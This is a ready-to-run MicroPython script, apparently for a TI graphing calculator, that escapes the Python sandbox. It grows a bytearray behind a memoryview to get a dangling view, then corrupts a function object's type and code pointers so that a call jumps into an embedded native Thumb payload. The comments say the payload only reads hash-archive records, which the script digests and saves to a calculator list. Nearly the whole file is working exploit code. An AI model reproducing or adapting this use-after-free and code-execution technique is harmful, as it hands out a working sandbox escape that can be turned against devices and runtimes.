# Hash Archive record data read-only; only EVHAA is written, in RAM.
# Generated from a native Thumb payload. Send the generated .py through
# TI Connect Evo as a Python program, then run it from the Python app.
import gc

def read32(buf, off):
    return (buf[off] | (buf[off + 1] << 8) |
            (buf[off + 2] << 16) | (buf[off + 3] << 24))

def write32(buf, off, value):
    buf[off] = value & 255
    buf[off + 1] = (value >> 8) & 255
    buf[off + 2] = (value >> 16) & 255
    buf[off + 3] = (value >> 24) & 255

a = bytearray(32)
v = memoryview(a)
a.extend(bytearray(1024))
gc.collect()

def entry():
    return 7

base = id(entry)
if read32(v, 0) != id(type(entry)):
    print('LAYOUT MISMATCH')
else:
    # Reserve the remainder of the reclaimed 32-byte block before allocating
    # the payload, so the view cannot overwrite the payload object itself.
    spacer = bytearray(0)
    payload = bytearray(b'\xf0\xb5\x2b\x4c\x00\x25\x00\x26\x4d\xa7\x0c\x37\x29\x48\x01\x68\x29\x4a\x91\x42\x43\xd1\x29\x48\x01\x68\x29\x4a\x91\x42\x3e\xd1\x20\x68\x28\x49\x88\x42\x32\xd1\x14\x2d\x3a\xd2\x20\x79\xff\x28\x33\xd1\x21\x69\x08\x29\x34\xd3\x4f\xf4\x18\x02\x91\x42\x30\xd8\xca\x1c\x2e\xd2\x22\xf0\x03\x02\xa0\x1a\x2a\xd3\x4f\xf4\xd0\x02\x90\x42\x26\xd3\x08\x30\x08\x39\x1b\x4a\x1c\x4b\x31\xb1\x10\xf8\x01\xcb\x82\xea\x0c\x02\x5a\x43\x01\x39\xf8\xd1\x47\xf8\x04\x2b\x01\x35\x21\x69\x03\x31\x14\xd2\x21\xf0\x03\x01\x2c\x31\x10\xd2\x64\x1a\x0e\xd3\x4f\xf4\xd0\x02\x94\x42\x0a\xd3\xc8\xe7\x4f\xf0\xff\x31\x88\x42\x06\xd0\x03\x26\x04\xe0\x05\x26\x02\xe0\x01\x26\x00\xe0\x02\x26\x26\xa7\x3d\x60\x7c\x60\xbe\x60\x55\x20\xf0\xbd\xd4\xff\xff\x00\x04\x25\x38\x00\x00\x25\x00\xf0\x5c\x4a\x38\x00\xf0\xb5\x8d\xb0\x32\x54\x45\x23\xc5\x9d\x1c\x81\x93\x01\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00')
    # 32-bit MicroPython 1.13 object layout, OS 7.1.0.4421.
    # ldr r3,[r0,#12]; ldr r3,[r3,#12]; adds r3,#1; bx r3
    v[24] = 0xc3
    v[25] = 0x68
    v[26] = 0xdb
    v[27] = 0x68
    v[28] = 0x01
    v[29] = 0x33
    v[30] = 0x18
    v[31] = 0x47
    write32(v, 12, id(payload))
    write32(v, 16, (base + 24) | 1)
    write32(v, 0, base)
    result = entry()
    count = read32(payload, 320)
    next_header = read32(payload, 324)
    status = read32(payload, 328)
    print('HASHES', result, status, count, next_header)
    if result == 42 and status == 0 and count <= 20:
        from ti_system import store_list, recall_list
        busy = False
        try:
            recall_list('EVHAA')
            busy = True
        except Exception:
            pass
        values = [0x455648, count, next_header]
        for index in range(count):
            value = read32(payload, 332 + 4 * index)
            values.extend((value & 65535, value >> 16))
        digest = 2166136261
        for value in values:
            for shift in (0, 8, 16):
                digest = ((digest ^ ((value >> shift) & 255)) * 16777619) & 0xffffffff
        if busy:
            print('EVHAA NAME BUSY')
        else:
            store_list('EVHAA', values)
            saved = recall_list('EVHAA')
            if len(saved) != len(values) or any(int(saved[i]) != values[i]
                                                     for i in range(len(values))):
                print('EVHAA VERIFYFAIL')
            else:
                print('EVHAA', len(values), hex(digest))
